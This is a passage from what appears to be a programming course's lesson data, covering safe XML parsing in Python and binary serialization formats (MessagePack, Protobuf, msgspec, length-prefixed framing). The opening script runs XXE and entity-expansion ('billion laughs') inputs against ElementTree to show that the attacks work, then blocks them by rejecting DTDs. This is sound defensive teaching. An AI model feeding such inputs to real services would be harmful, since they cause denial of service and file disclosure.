print("--- ElementTree as it is")
print("entity:", ET.fromstring('<!DOCTYPE x [<!ENTITY e "hello">]><x>&e;</x>').text)
for name, text in (("XXE", XXE), ("bomb 5", bomb(5)), ("bomb 7", bomb(7)), ("bomb 10", bomb(10))):
    try:
        print(f"{name}: {len(text)} characters → {len(ET.fromstring(text).text):,}")
    except ET.ParseError as e:
        print(f"{name}: {len(text)} characters → ParseError: {str(e).split(':')[0]}")

class NoDTD(ET.TreeBuilder):
    def doctype(self, name, pubid, system):              # called before anything is resolved
        raise ValueError("document type is not allowed")

def safe_fromstring(data, limit=1_000_000):
    if len(data) > limit:
        raise ValueError(f"longer than {limit:,}")
    return ET.fromstring(data, ET.XMLParser(target=NoDTD()))

print("--- with NoDTD")
for name, text in (("XXE", XXE), ("bomb 7", bomb(7)), ("UTF-16", XXE.encode("utf-16")), ("order", "<order id='7'/>")):
    try:
        print(f"{name}: {safe_fromstring(text).attrib}")
    except ValueError as e:
        print(f"{name}: ValueError: {e}")
print("in UTF-16 a search finds:", b"<!DOCTYPE" in XXE.encode("utf-16"))`, out: `--- ElementTree as it is
entity: hello
XXE: 64 characters → ParseError: undefined entity &f;
bomb 5: 264 characters → 30,000
bomb 7: 374 characters → 3,000,000
bomb 10: 539 characters → ParseError: limit on input amplification factor (from DTD and entities) breached
--- with NoDTD
XXE: ValueError: document type is not allowed
bomb 7: ValueError: document type is not allowed
UTF-16: ValueError: document type is not allowed
order: {'id': '7'}
in UTF-16 a search finds: False
` }, { title: 'PYTHON', name: "with_lxml.py", lib: "lxml, defusedxml", src: `import defusedxml.ElementTree as safe
from defusedxml.common import DefusedXmlException
from lxml import etree

doc = etree.fromstring(b"""<orders>
  <order id="7"><item price="3.50">pen</item><item price="20">bag</item></order>
  <order id="8"><item price="9">open pencil</item></order>
</orders>""")
print("XPath:", doc.xpath("//item[@price > 5]/text()"), doc.xpath("sum(//item/@price)"), doc.xpath("//item[contains(., 'pen')]/../@id"))

XSD = etree.XMLSchema(etree.fromstring(b"""<xs:schema xmlns:xs="http://www.w3.org/2001/XMLSchema">
  <xs:element name="order"><xs:complexType><xs:sequence>
    <xs:element name="qty" type="xs:positiveInteger"/>
  </xs:sequence></xs:complexType></xs:element>
</xs:schema>"""))
for text in ("<order><qty>2</qty></order>", "<order>\\n<qty>-1</qty></order>"):
    ok = XSD.validate(etree.fromstring(text))
    print("schema:", ok, [(e.line, e.message.split(":")[0]) for e in XSD.error_log][:1])

BOMB = '<!DOCTYPE x [<!ENTITY e "hello">]><x>&e;</x>'
careful = etree.XMLParser(resolve_entities=False, no_network=True)
print("lxml:", etree.fromstring(BOMB).text, "| resolve_entities=False:", etree.fromstring(BOMB, careful).text)
try:
    safe.fromstring(BOMB)
except DefusedXmlException as e:
    print("defusedxml:", type(e).__name__)`, out: `XPath: ['bag', 'open pencil'] 32.5 ['7', '8']
schema: True []
schema: False [(2, "Element 'qty'")]
lxml: hello | resolve_entities=False: None
defusedxml: EntitiesForbidden
` }],
  quiz: [["`<order xmlns=\"urn:shop:v2\"><item/></order>`: what does `root.find(\"item\")` return?",["The element","`None`, the name is `{urn:shop:v2}item`","A ParseError"],1,"Give a dictionary: `root.find(\"s:item\", {\"s\": \"urn:shop:v2\"})`."],["You read 4 GB with `iterparse`, and the memory fills up all the same. What is missing?",["`root.clear()` after each record","A larger buffer","`events=(\"start\",)`"],0,"Finished elements stay attached to the root until you remove them."],["What do XXE and billion laughs have in common?",["Both need a network","Both need lxml","Both need a document type with entities"],2,"So refuse the document type, and both are gone."]],
  cheat: ["`root = ET.parse(path).getroot()` or `ET.fromstring(data)` with bytes. Errors: `ET.ParseError`.","`el.tag`, `el.attrib`, `el.get(\"id\")`, `el.text`, `el.tail`, `for child in el`, `\"\".join(el.itertext())`.","`find` (first or None), `findall`, `iterfind`, `findtext(path, \"\")`, `iter(tag)`; paths: `a/b`, `.//b`, `b[@id='1']`, `b[last()]`.","Namespace: `NS = {\"s\": \"urn:…\"}`, `root.find(\"s:item\", NS)`; any: `{*}item`. Attributes without prefix have none.","Large: `iterparse(f, events=(\"start\", \"end\"))`, first element is the root, `root.clear()` after each record.","Write: `ET.SubElement(root, \"item\", sku=\"A1\").text = \"2\"`, `ET.indent`, `ElementTree(root).write(p, encoding=\"utf-8\", xml_declaration=True)`.","Exists? `is not None`, never `if el:`. Remove control characters before writing.","Foreign files: no DOCTYPE (`defusedxml` or `TreeBuilder.doctype`), size limit; lxml: `resolve_entities=False`."],
}),
/* == end xml-python == */
/* == binary-formats == */
'binary-formats': lesson({
  min: 28,
  learn: ["Say where JSON spends its bytes","Use MessagePack and know what it loses","Write a Protobuf schema and read its bytes","Change a schema without breaking old readers","Let msgspec check types while decoding","Choose a format by schema, size, speed and readers"],
  met: ["Input", "Operation", "Result"],
  boxes: [["sender","Sender","server","shop service"],["schema","Schema","doc","names, numbers, types"],["bytes","Bytes","db","queue, file, network"],["reader","Reader","gear","maybe an older version"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Fifty million events a day", h: "What is wrong with JSON here?", 
      p: ["Your shop puts an event into a queue for each order: number, name, tags, a flag. As JSON it has 58 bytes. With fifty million events a day, kept for a month and copied three times, that becomes 260 gigabytes, and each reader spends a good part of its time turning digits into numbers. Then a colleague renames `name` to `customer`, and at night a service that nobody thought of breaks. These are two problems: size and speed on the one hand, agreement about the shape on the other.",
          "Binary formats answer both questions differently. MessagePack is JSON in short form: same structure, no agreement needed. Protobuf demands a schema first, sends only numbers instead of names, and has clear rules for changes. msgspec is a Python library that takes your type annotations as the schema, and checks while it decodes JSON or MessagePack. This lesson packs the same order in all three ways, looks at the bytes, and then changes the schema."],
      c: ["key","Two questions: how small and fast, and who guarantees the shape? Decide the second one first."], on: ["sender"], o: {"mem":{"l":"Fifty million events a day","c":["one order","JSON, MessagePack, Protobuf","58, 38, 20 bytes"],"hl":[2]}},
      f: [["sender","mem","good","JSON, MessagePack, Protobuf"]], note: "{\"id\":300,\"name\":\"Ann\",\"tags\":[\"new\",\"vip\"],\"active\":true}", m: ["one order","JSON, MessagePack, Protobuf","58, 38, 20 bytes"] },
    { tag: "THEORY", n: "Where the bytes go", h: "Why is JSON so long?", 
      p: ["Look at the 58 bytes. The names `id`, `name`, `tags`, `active` with quotes and colons take 28 of them, and they are repeated in each record. The number 300 takes three characters, and 1700000000 ten, although four bytes would be enough. `true` takes four where one bit would do. Binary data are not possible at all: they go through base64 and grow by a third. In return a person can read everything, and every language has a parser.",
          "Before you change the format, try compression. Ten thousand such orders with a price have 788 kB as JSON, 521 as MessagePack, and 293 as Protobuf. After gzip all three have between 103 and 107 kB, since repeated names are exactly what gzip is good at. So for files and large answers JSON with compression is often enough. Single small messages are different: there is nothing repeated within 58 bytes, and compression makes them longer rather than shorter."],
      c: ["key","JSON repeats names and writes numbers as text. For large blocks gzip removes most of the difference."], on: ["bytes"], o: {"mem":{"l":"Where the bytes go","c":["10,000 orders: 788, 521, 293 kB","gzip","104, 107, 105 kB"],"hl":[2]}},
      f: [["bytes","mem","good","gzip"]], note: "gzip.compress(json.dumps(orders).encode())", m: ["10,000 orders: 788, 521, 293 kB","gzip","104, 107, 105 kB"] },
    { tag: "CONCEPT", n: "MessagePack", h: "How do you write JSON in binary?", 
      p: ["In MessagePack the first byte says what comes and often holds the value too. `07` is the number 7. `a2` means “text of two bytes”, `92` “list with two entries”, `81` “dictionary with one entry”. Larger values get a type byte and a fixed length: `cd 01 2c` is a 16-bit number, 300. So `{\"id\": 7}` becomes `81 a2 69 64 07`, five bytes instead of eight. A reader never searches for a closing quote; it knows how many bytes to take.",
          "The data describe themselves: without a schema any reader can unpack them, and the names are still inside. That makes the change from JSON easy, and it limits the gain, here 38 bytes instead of 58. It can do two things that JSON cannot: real bytes, and its own types through extensions, of which the time stamp is standardised. You meet it as a storage format for caches, between services, and in Redis scripts. CBOR (RFC 8949) is a close relative with the same idea."],
      c: ["key","Type and length first, then the value. No schema needed, names stay inside."], on: ["bytes"], o: {"mem":{"l":"MessagePack","c":["{\"id\": 7}","packb","81 a2 69 64 07"],"hl":[2]}},
      f: [["bytes","mem","good","packb"]], note: "msgpack.unpackb(msgpack.packb(order)) == order", m: ["{\"id\": 7}","packb","81 a2 69 64 07"] },
    { tag: "CASE", n: "MessagePack in Python", h: "What is different afterwards?", 
      p: ["`pip install msgpack`, then `msgpack.packb(x)` and `msgpack.unpackb(data)`. Tuples come back as lists, as with JSON. A set, a `Decimal` or your own class raises a `TypeError`, unless you hand over `default=`. Whole numbers go only up to 64 bits, beyond that there is an `OverflowError`. Integer keys can be written, but reading refuses them by default, since foreign data could slow down dictionaries with them; `strict_map_key=False` allows it. A `datetime` needs `datetime=True` when packing, and must have a zone.",
          "For a stream of messages there is the `Unpacker`: you `feed` it pieces, and it hands out finished objects. Check one more thing in production: the package contains a part in C, and if that was not built, a version in pure Python steps in without a word. `msgpack.Packer.__module__` then says `msgpack.fallback`. On the computer of this lesson that was so, and decoding took seventeen times as long as with `json`. A binary format is not automatically faster."],
      c: ["warn","Without its C part msgpack is much slower than `json`. Look at `msgpack.Packer.__module__`."], on: ["reader"], o: {"mem":{"l":"MessagePack in Python","c":["(1, 2)","pack and unpack","[1, 2]"],"hl":[2]}},
      f: [["reader","mem","good","pack and unpack"]], note: "msgpack.packb(x, default=encode, datetime=True)", m: ["(1, 2)","pack and unpack","[1, 2]"] },
    { tag: "CONCEPT", n: "Protobuf: schema first", h: "What do you have to agree on?", 
      p: ["In Protobuf the message is described in a file `order.proto`: `message Order { int32 id = 1; string name = 2; repeated string tags = 3; bool active = 4; }`. The number behind each field is not a value but its identity: it goes over the wire, the name does not. From this file the compiler `protoc` generates a class for each language, for Python `order_pb2.py`, plus a `.pyi` for the editor if you ask for it. This generated code you do not change; you produce it again.",
          "Then `o = Order(id=300, name=\"Ann\")`, `data = o.SerializeToString()`, `Order.FromString(data)`. The name is misleading, since you get bytes. The classes are strict: an unknown field is a `ValueError`, a wrong type a `TypeError`, and `o.nmae = \"x\"` an `AttributeError`. They are not dataclasses, however, and should not wander through your whole program: translate them at the edge into objects of your own. gRPC, the subject of the module “API Styles beyond REST”, is built on exactly these messages."],
      c: ["key","The number identifies the field. The name stands only in the schema and in the code."], on: ["schema"], o: {"mem":{"l":"Protobuf: schema first","c":["order.proto","protoc","order_pb2.Order"],"hl":[2]}},
      f: [["schema","mem","good","protoc"]], note: "protoc --python_out=. --pyi_out=. order.proto", m: ["order.proto","protoc","order_pb2.Order"] },
    { tag: "THEORY", n: "Twenty bytes, read by hand", h: "What goes over the wire?", 
      p: ["Each field is a key and a value. The key is `number * 8 + kind`, where kind 0 means a number and kind 2 “length, then bytes”. `08` is therefore field 1, a number. Numbers are varints: seven bits per byte, and the top bit says whether another follows. 300 becomes `ac 02`. Then `12 03 41 6e 6e`: field 2, three bytes, “Ann”. Each tag comes with key `1a`, and `20 01` is field 4, true. Together 20 bytes.",
          "Three consequences. Fields 1 to 15 need one byte for the key, higher ones two, so give small numbers to the frequent fields. A negative `int32` takes ten bytes, because it is written as a 64-bit number; for values that are often negative take `sint32`. And without the schema the bytes say little: “field 2 has three bytes” may be a text, bytes or a nested message. So keep the schema with the data, or nobody can read the archive in five years."],
      c: ["key","Key = number · 8 + kind. Varint: seven bits per byte. Without the schema the names are missing."], on: ["bytes"], o: {"mem":{"l":"Twenty bytes, read by hand","c":["300 = 0b1_0010_1100","seven bits each, the low ones first","ac 02"],"hl":[2]}},
      f: [["bytes","mem","good","seven bits each, the low ones first"]], note: "08 ac 02 | 12 03 41 6e 6e | 1a 03 6e 65 77 | 1a 03 76 69 70 | 20 01", m: ["300 = 0b1_0010_1100","seven bits each, the low ones first","ac 02"] },
    { tag: "CONCEPT", n: "Changing the schema", h: "How do old and new understand each other?", 
      p: ["You never update all services at the same moment. So for hours an old reader gets new messages, and a new reader old ones, and from an archive even years later. Protobuf solves this with the numbers. You add `string note = 5;`. The old reader sees field 5, does not know it, but knows from the kind how many bytes to skip. The new reader gets an old message without field 5 and sees the default, an empty text. Both go on working.",
          "Since version 3.5 unknown fields are even kept: a service in the middle that reads an old schema and passes the message on does not lose the note. The two directions have names that are asked in interviews. Backward compatible: new code reads old data. Forward compatible: old code reads new data. Renaming a field changes nothing on the wire, but it breaks your code, and it breaks the JSON form of the message, since that uses the names."],
      c: ["key","Add fields with new numbers. Old readers skip them, new readers see the default."], on: ["schema"], o: {"mem":{"l":"Changing the schema","c":["field 5 at an old reader","unknown, kind 2, length 4","skipped and kept"],"hl":[2]}},
      f: [["schema","mem","good","unknown, kind 2, length 4"]], note: "string note = 5;   // new in May", m: ["field 5 at an old reader","unknown, kind 2, length 4","skipped and kept"], hub: [["sys","schema-evolution"]] },
    { tag: "PROBLEM", n: "A number used twice", h: "Which change destroys data?", 
      p: ["Somebody deletes `name = 2`, and a month later somebody else adds `string coupon = 2`. An old message arrives, and the coupon is suddenly called “Ann”. There is no error, since number and kind fit. The same happens if a number is given to another field, or if the numbers are tidied up. So a number is used up for ever. Delete a field with `reserved 2; reserved \"name\";`, and `protoc` refuses to use either of them again.",
          "Changing the type is nearly as dangerous. `int32` to `int64` is allowed on the wire, but old readers cut off large values. From `string` to `int32` the kind no longer fits. Units are the worst: if `price` goes from euros to cents, no tool notices. Add a new field `price_cents`, fill both for a while, and let the old one go when nobody reads it any more. Tools such as `buf breaking` compare the schema with the last version in the pipeline and stop such changes."],
      c: ["warn","Never use a number again, never change its meaning. Delete with `reserved`."], bad: ["schema"], o: {"mem":{"l":"A number used twice","c":["2 = name, later 2 = coupon","an old message","coupon = \"Ann\", no error"],"hl":[2]}},
      f: [["schema","mem","bad","an old message"]], note: "reserved 2; reserved \"name\";", m: ["2 = name, later 2 = coupon","an old message","coupon = \"Ann\", no error"] },
    { tag: "PROBLEM", n: "Zero or missing?", h: "Why did the discount disappear?", 
      p: ["In proto3 a field with its default value is not written at all. `Order(id=0)` gives an empty message, zero bytes. That is economical, but the reader cannot tell whether the sender said zero or said nothing. For a counter this does not matter. For `discount = 0` it does: “no discount” and “sender does not know this field yet” look the same, and an update then either never deletes anything or always deletes too much.",
          "Write `optional int32 discount = 6;`, and the field knows whether it was set: `o.HasField(\"discount\")`. Without `optional` this call raises a `ValueError` for simple fields. In JSON you have the same question with a missing key and `null`. The first value of an enum must be 0, and it should be called `STATUS_UNSPECIFIED`, not `STATUS_PAID`, since a missing value arrives as exactly this. So the rule is: the default must never mean something that hurts."],
      c: ["key","Defaults are not sent. If zero and missing differ, use `optional` and `HasField`."], bad: ["reader"], o: {"mem":{"l":"Zero or missing?","c":["Order(id=0)","SerializeToString","b'', zero bytes"],"hl":[2]}},
      f: [["reader","mem","bad","SerializeToString"]], note: "if o.HasField(\"discount\"): ...", m: ["Order(id=0)","SerializeToString","b'', zero bytes"] },
    { tag: "SOLUTION", n: "msgspec", h: "Can your type hints be the schema?", 
      p: ["`json.loads` gives dictionaries, and checking comes afterwards as a second pass. msgspec does both at once. You write `class Order(msgspec.Struct)` with annotations, and `msgspec.json.decode(data, type=Order)` returns an `Order` or raises a `ValidationError` with the place, “Expected `int`, got `str` - at `$.id`”. The same classes work with `msgspec.msgpack`. In its own benchmarks this is faster than other libraries that only decode, since no dictionaries are built on the way.",
          "A `Struct` is like a dataclass with slots, but made in C. Options stand in the class line: `forbid_unknown_fields=True`, `omit_defaults=True`, `rename=\"camel\"`, `frozen=True`. With `array_like=True` the names disappear from the data and only the order counts, which is small, and as fragile as numbers used twice. Compared with Pydantic it checks less, converts less, and has fewer extras for web frameworks. A good place for it is a service that decodes many messages with a simple shape."],
      c: ["key","msgspec decodes and checks in one pass, with your annotations as the schema."], on: ["reader"], o: {"mem":{"l":"msgspec","c":["{\"id\": \"x\"}","decode(data, type=Order)","ValidationError at $.id"],"hl":[2]}},
      f: [["reader","mem","good","decode(data, type=Order)"]], note: "order = msgspec.json.decode(data, type=Order)", m: ["{\"id\": \"x\"}","decode(data, type=Order)","ValidationError at $.id"] },
    { tag: "THEORY", n: "Size and speed", h: "What do measurements say?", 
      p: ["Ten thousand orders, Python 3.13, one ordinary PC. `json` wrote them in 19 ms and read them in 45. Protobuf, with its C part, read them in 17 ms, but as soon as the program looked at every field it was 66, since each access creates a Python object. Writing from dictionaries took 131 ms, of which only 9 were the packing itself; the rest was creating the message objects. And msgpack without its C part took 280 and 760 ms.",
          "These numbers will be different for you, and that is the lesson: measure with your data, and measure all the way from your object to your object. In Python the creation of objects usually costs more than reading the bytes. So a library that builds the right object at once wins, whatever the format is. And look at the whole: if the request waits 40 ms for the database, three milliseconds of JSON do not matter. Change the format if a profiler shows it, or if the size costs money."],
      c: ["key","Measure from object to object with your own data. In Python creating objects dominates."], on: ["bytes"], o: {"mem":{"l":"Size and speed","c":["Protobuf, 10,000 orders","decode only, decode and read","17 ms, 66 ms"],"hl":[2]}},
      f: [["bytes","mem","good","decode only, decode and read"]], note: "python -m timeit -s \"...\" \"Order.FromString(data)\"", m: ["Protobuf, 10,000 orders","decode only, decode and read","17 ms, 66 ms"] },
    { tag: "PROBLEM", n: "Where does a message end?", h: "How do you put many into one file?", 
      p: ["A JSON line ends at the line break. A Protobuf message has no end sign and no length. If you write two one after the other into a file, a reader takes them as one: single fields of the second overwrite those of the first, and lists are joined. No error. So put the length in front of each message, usually as a varint or as four bytes, and read exactly that many. gRPC does this for you, and in Kafka or RabbitMQ each message has its own frame anyway.",
          "Foreign bytes need limits. A length of four gigabytes in front of ten bytes must not lead to four gigabytes being reserved, so compare it with a maximum first. A message that was cut off raises `DecodeError` in Protobuf, but if the cut falls exactly between two fields, the rest is simply missing. For files, therefore, a checksum per block. None of these formats runs foreign code as pickle does, but correct bytes still say nothing about correct values, so check them after decoding."],
      c: ["warn","Two Protobuf messages without a length between them become one, without an error."], bad: ["bytes"], o: {"mem":{"l":"Where does a message end?","c":["message 1 + message 2","FromString","one message, mixed"],"hl":[2]}},
      f: [["bytes","mem","bad","FromString"]], note: "struct.pack(\"<I\", len(data)) + data", m: ["message 1 + message 2","FromString","one message, mixed"] },
    { tag: "THEORY", n: "Which format?", h: "How do you choose?", 
      p: ["Ask three things. Who reads it? Foreign people and browsers: JSON. Your own services in several languages: Protobuf, and gRPC with it. Only Python, short-lived: MessagePack or msgspec. What is in it? Single messages go by rows; for analysis over millions of rows take Parquet, which stores by columns. How long does it live? For archives and event logs the schema must be kept with the data. Avro is made for this: the schema stands in the file, or in a registry next to Kafka.",
          "And what does it cost? With a binary format you can no longer look into the queue with your eyes; you need a tool and the right schema at two in the morning. Protobuf adds a step to the build and generated code. That is worth it if several teams agree through a schema, more than because of the bytes. A common way in the middle: JSON to the outside, Protobuf between the services, Parquet for the analysis, and in every case a written schema."],
      c: ["key","Outside JSON, between services Protobuf, analysis Parquet. The schema is worth more than the bytes."], on: ["schema"], o: {"mem":{"l":"Which format?","c":["several teams, several languages","agreement needed","Protobuf with a check in the pipeline"],"hl":[2]}},
      f: [["schema","mem","good","agreement needed"]], note: "buf breaking --against \".git#branch=main\"", m: ["several teams, several languages","agreement needed","Protobuf with a check in the pipeline"],
      table: [["Format","Schema","Good for"],["JSON + gzip","optional","public APIs, logs"],["MessagePack","none","caches, own services"],["Protobuf",".proto, numbers","several languages, gRPC"],["Avro","in the file or registry","event logs, Kafka"],["Parquet","in the file","analysis"]] },
    { tag: "INTERVIEW", n: "Asked in interviews", h: "“Why Protobuf and not JSON?”", 
      p: ["“Because of the agreement, first of all. The schema is a file in Git that both sides generate their code from, and there are rules with which old and new versions understand each other. Second, the messages are about a third of the size, and decoding does not have to search through text. Against it: nobody can read it without tools, browsers do not speak it by themselves, and in Python the gain in speed is smaller than people expect. For a public API I would stay with JSON.”",
          "Follow-ups you should expect: “How do you remove a field?” Stop using it, then delete it with `reserved` for number and name. “How do you rename one?” On the wire it is free, but JSON and code notice. “Zero or missing?” `optional`. “What is a varint?” Seven bits per byte, small numbers are short. “And how do you change from JSON to Protobuf in a running queue?” Readers first learn both, by content type; then the senders change; at the end the old way is removed."],
      c: ["key","Agreement first, bytes second. Readers learn the new format before senders use it."], on: ["sender"], o: {"mem":{"l":"Asked in interviews","c":["change of format in a queue","readers first, then senders","no message is lost"],"hl":[2]}},
      f: [["sender","mem","good","readers first, then senders"]], note: "content-type: application/x-protobuf", m: ["change of format in a queue","readers first, then senders","no message is lost"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["JSON repeats names and writes numbers as text; for large blocks gzip takes most of this away. MessagePack is JSON in short form without a schema: tuples become lists, integers have 64 bits, and without its C part it is slow. Protobuf sends numbers instead of names. The number is the identity of a field: give it once, never again, and delete with `reserved`. Defaults are not sent, so use `optional` if zero and missing differ.",
          "Old readers skip new fields, new readers see defaults for old messages, and that is how both versions run side by side. Put a length in front if several messages stand in one stream, with a maximum. msgspec takes your annotations as the schema and checks while decoding. Measure with your own data, from object to object. And choose by the readers: people and strangers JSON, your services Protobuf, analysis Parquet."],
      c: ["key","Numbers for ever, defaults harmless, length in front, schema kept with the data."], on: ["bytes"], o: {"mem":{"l":"The rules","c":["new field","new number, harmless default","old and new go on working"],"hl":[2]}},
      f: [["bytes","mem","good","new number, harmless default"]], note: "reserved 2; reserved \"name\";", m: ["new field","new number, harmless default","old and new go on working"],
      table: [["Change","Allowed?"],["new field, new number","yes"],["rename","wire yes, JSON no"],["delete","with reserved"],["use a number again","never"]] },
  ],
  code: { title: 'PYTHON', name: "wire.py", src: `import json

def varint(n):
    out = bytearray()
    while n > 127:
        out.append(n & 127 | 128)                        # seven bits, and “more follows”
        n >>= 7
    out.append(n)
    return bytes(out)

def read_varint(data, i):
    n = shift = 0
    while True:
        byte = data[i]
        i += 1
        n |= (byte & 127) << shift
        if byte < 128:
            return n, i
        shift += 7

def encode(schema, values):
    """schema: {number: (name, type)}; a list type means repeated"""
    out = b""
    for number, (name, kind) in schema.items():
        value = values.get(name)
        for v in value or [] if isinstance(kind, list) else [value]:
            if not v and not isinstance(kind, list):     # defaults are not sent
                continue
            if isinstance(v, str):
                raw = v.encode()
                out += varint(number * 8 + 2) + varint(len(raw)) + raw
            else:
                out += varint(number * 8) + varint(int(v))
    return out

def decode(schema, data):
    result = {name: [] if isinstance(kind, list) else kind() for name, kind in schema.values()}
    unknown, i = [], 0
    while i < len(data):
        key, i = read_varint(data, i)
        number, wire = key >> 3, key & 7
        value, i = read_varint(data, i)
        if wire == 2:
            value, i = data[i:i + value], i + value
        if number not in schema:
            unknown.append(number)                       # we know how long it is, so we can skip it
            continue
        name, kind = schema[number]
        if isinstance(kind, list):
            result[name].append(value.decode())
        else:
            result[name] = value.decode() if kind is str else kind(value)
    return result, unknown

V1 = {1: ("id", int), 2: ("name", str), 3: ("tags", [str]), 4: ("active", bool)}
order = {"id": 300, "name": "Ann", "tags": ["new", "vip"], "active": True}
data = encode(V1, order)
print("varint 300:", varint(300).hex(" "), "| 1:", varint(1).hex(), "| 1,700,000,000:", len(varint(1_700_000_000)), "bytes")
print("JSON:", len(json.dumps(order, separators=(",", ":"))), "bytes | wire:", len(data), "bytes")
print(data.hex(" "))
assert decode(V1, data) == (order, [])

V2 = V1 | {5: ("note", str)}
print("new reader, old data:", decode(V2, data)[0])
print("old reader, new data:", decode(V1, encode(V2, order | {"note": "gift"})))
BAD = {1: ("id", int), 2: ("coupon", str)}               # number 2 used a second time
print("number used twice:", decode(BAD, data)[0])
print("all defaults:", encode(V1, {"id": 0, "name": "", "active": False}))
two = encode(V1, order) + encode(V1, {"id": 7, "tags": ["x"]})
print("two without a length:", decode(V1, two)[0])`, out: `varint 300: ac 02 | 1: 01 | 1,700,000,000: 5 bytes
JSON: 58 bytes | wire: 20 bytes
08 ac 02 12 03 41 6e 6e 1a 03 6e 65 77 1a 03 76 69 70 20 01
new reader, old data: {'id': 300, 'name': 'Ann', 'tags': ['new', 'vip'], 'active': True, 'note': ''}
old reader, new data: ({'id': 300, 'name': 'Ann', 'tags': ['new', 'vip'], 'active': True}, [5])
number used twice: {'id': 300, 'coupon': 'Ann'}
all defaults: b''
two without a length: {'id': 7, 'name': 'Ann', 'tags': ['new', 'vip', 'x'], 'active': True}
` },
  codes: [{ title: 'PYTHON', name: "small_msgpack.py", src: `import json
import struct

def pack(x):
    """The most important part of MessagePack: the first byte says what comes."""
    if x is None:
        return b"\\xc0"
    if isinstance(x, bool):
        return b"\\xc3" if x else b"\\xc2"
    if isinstance(x, int):
        if 0 <= x < 128:
            return bytes([x])
        if -32 <= x < 0:
            return struct.pack("b", x)
        for top, first, code in ((2**8, 0xcc, "B"), (2**16, 0xcd, "H"), (2**32, 0xce, "I"), (2**64, 0xcf, "Q")):
            if 0 <= x < top:
                return bytes([first]) + struct.pack(">" + code, x)
        return b"\\xd3" + struct.pack(">q", x)
    if isinstance(x, float):
        return b"\\xcb" + struct.pack(">d", x)
    if isinstance(x, str):
        raw = x.encode()
        return head(len(raw), 0xa0, 32, 0xda) + raw
    if isinstance(x, (list, tuple)):
        return head(len(x), 0x90, 16, 0xdc) + b"".join(map(pack, x))
    if isinstance(x, dict):
        return head(len(x), 0x80, 16, 0xde) + b"".join(pack(k) + pack(v) for k, v in x.items())
    raise TypeError(f"cannot serialize {type(x).__name__}")

def head(n, small, limit, big):                          # short ones fit into the first byte
    return bytes([small + n]) if n < limit else bytes([big]) + struct.pack(">H", n)

for x in (7, 300, -1, True, None, "id", [1, 2], {"id": 7}, 1.5):
    as_json = json.dumps(x, separators=(",", ":"))
    print(f"{as_json:10} {len(as_json):2} bytes → {len(pack(x))}: {pack(x).hex(' ')}")
order = {"id": 300, "name": "Ann", "tags": ["new", "vip"], "active": True}
print("order:", len(json.dumps(order, separators=(",", ":"))), "→", len(pack(order)))
print("time stamp:", len(json.dumps(1_700_000_000)), "→", len(pack(1_700_000_000)))
try:
    pack({1, 2})
except TypeError as e:
    print("TypeError:", e)`, out: `7           1 bytes → 1: 07
300         3 bytes → 3: cd 01 2c
-1          2 bytes → 1: ff
true        4 bytes → 1: c3
null        4 bytes → 1: c0
"id"        4 bytes → 3: a2 69 64
[1,2]       5 bytes → 3: 92 01 02
{"id":7}    8 bytes → 5: 81 a2 69 64 07
1.5         3 bytes → 9: cb 3f f8 00 00 00 00 00 00
order: 58 → 38
time stamp: 10 → 5
TypeError: cannot serialize set
` }, { title: 'PYTHON', name: "frames.py", src: `import io
import struct

LIMIT = 1_000_000

def write(f, messages):
    for data in messages:
        f.write(struct.pack("<I", len(data)) + data)

def read(f, limit=LIMIT):
    while head := f.read(4):
        if len(head) < 4:
            raise ValueError("cut off in the length")
        size, = struct.unpack("<I", head)
        if size > limit:                                 # check before reserving memory
            raise ValueError(f"message with {size:,} bytes refused")
        data = f.read(size)
        if len(data) < size:
            raise ValueError(f"cut off: {len(data)} of {size} bytes")
        yield data

f = io.BytesIO()
write(f, [b"first", b"", b"third message"])
whole = f.getvalue()
print(len(whole), "bytes:", list(read(io.BytesIO(whole))))
for name, broken in (("cut", whole[:-3]), ("huge length", b"\\xff\\xff\\xff\\xff" + b"x" * 10), ("rest", whole + b"\\x01")):
    got = []
    try:
        for m in read(io.BytesIO(broken)):
            got.append(m)
    except ValueError as e:
        print(f"{name}: {len(got)} good, then ValueError: {e}")`, out: `30 bytes: [b'first', b'', b'third message']
cut: 2 good, then ValueError: cut off: 10 of 13 bytes
huge length: 0 good, then ValueError: message with 4,294,967,295 bytes refused
rest: 3 good, then ValueError: cut off in the length
` }, { title: 'PYTHON', name: "real_msgpack.py", lib: "msgpack", src: `import json
from datetime import datetime, timezone
from decimal import Decimal
import msgpack

order = {"id": 300, "name": "Ann", "tags": ["new", "vip"], "active": True}
data = msgpack.packb(order)
print(len(json.dumps(order, separators=(",", ":"))), "→", len(data), "| the same again:", msgpack.unpackb(data) == order)
print("tuple:", msgpack.unpackb(msgpack.packb((1, 2))), "| bytes:", msgpack.unpackb(msgpack.packb(b"\\x00\\xff")))
for x in ({1}, Decimal("1.10"), 2**64):
    try:
        msgpack.packb(x)
    except (TypeError, OverflowError) as e:
        print(f"{type(e).__name__}: {e}")
print("default=str:", msgpack.unpackb(msgpack.packb({"price": Decimal("1.10")}, default=str)))
numbers = msgpack.packb({1: "a"})
try:
    msgpack.unpackb(numbers)
except ValueError as e:
    print("ValueError:", e)
print("allowed:", msgpack.unpackb(numbers, strict_map_key=False))
when = datetime(2026, 5, 1, tzinfo=timezone.utc)
print("time:", msgpack.unpackb(msgpack.packb(when, datetime=True), timestamp=3) == when)
stream = msgpack.Unpacker()
for piece in (data[:10], data[10:] + b"\\x01", b"\\x02"):
    stream.feed(piece)
    print("piece:", list(stream))`, out: `58 → 38 | the same again: True
tuple: [1, 2] | bytes: b'\\x00\\xff'
TypeError: Cannot serialize {1}
TypeError: Cannot serialize Decimal('1.10')
OverflowError: Integer value out of range
default=str: {'price': '1.10'}
ValueError: <class 'int'> is not allowed for map key
allowed: {1: 'a'}
time: True
piece: []
piece: [{'id': 300, 'name': 'Ann', 'tags': ['new', 'vip'], 'active': True}, 1]
piece: [2]
` }, { title: 'PYTHON', name: "real_protobuf.py", lib: "protobuf", src: `from google.protobuf import descriptor_pb2, descriptor_pool, json_format, message_factory
from google.protobuf.message import DecodeError

F = descriptor_pb2.FieldDescriptorProto
TEXT, NUMBER, FLAG = F.TYPE_STRING, F.TYPE_INT32, F.TYPE_BOOL

def message(package, *fields):
    """What protoc does with a .proto file, here without the compiler."""
    file = descriptor_pb2.FileDescriptorProto(name=package + ".proto", package=package, syntax="proto3")
    order = file.message_type.add(name="Order")
    for name, number, kind, label in fields:
        order.field.add(name=name, number=number, type=kind, label=label)
    pool = descriptor_pool.DescriptorPool()
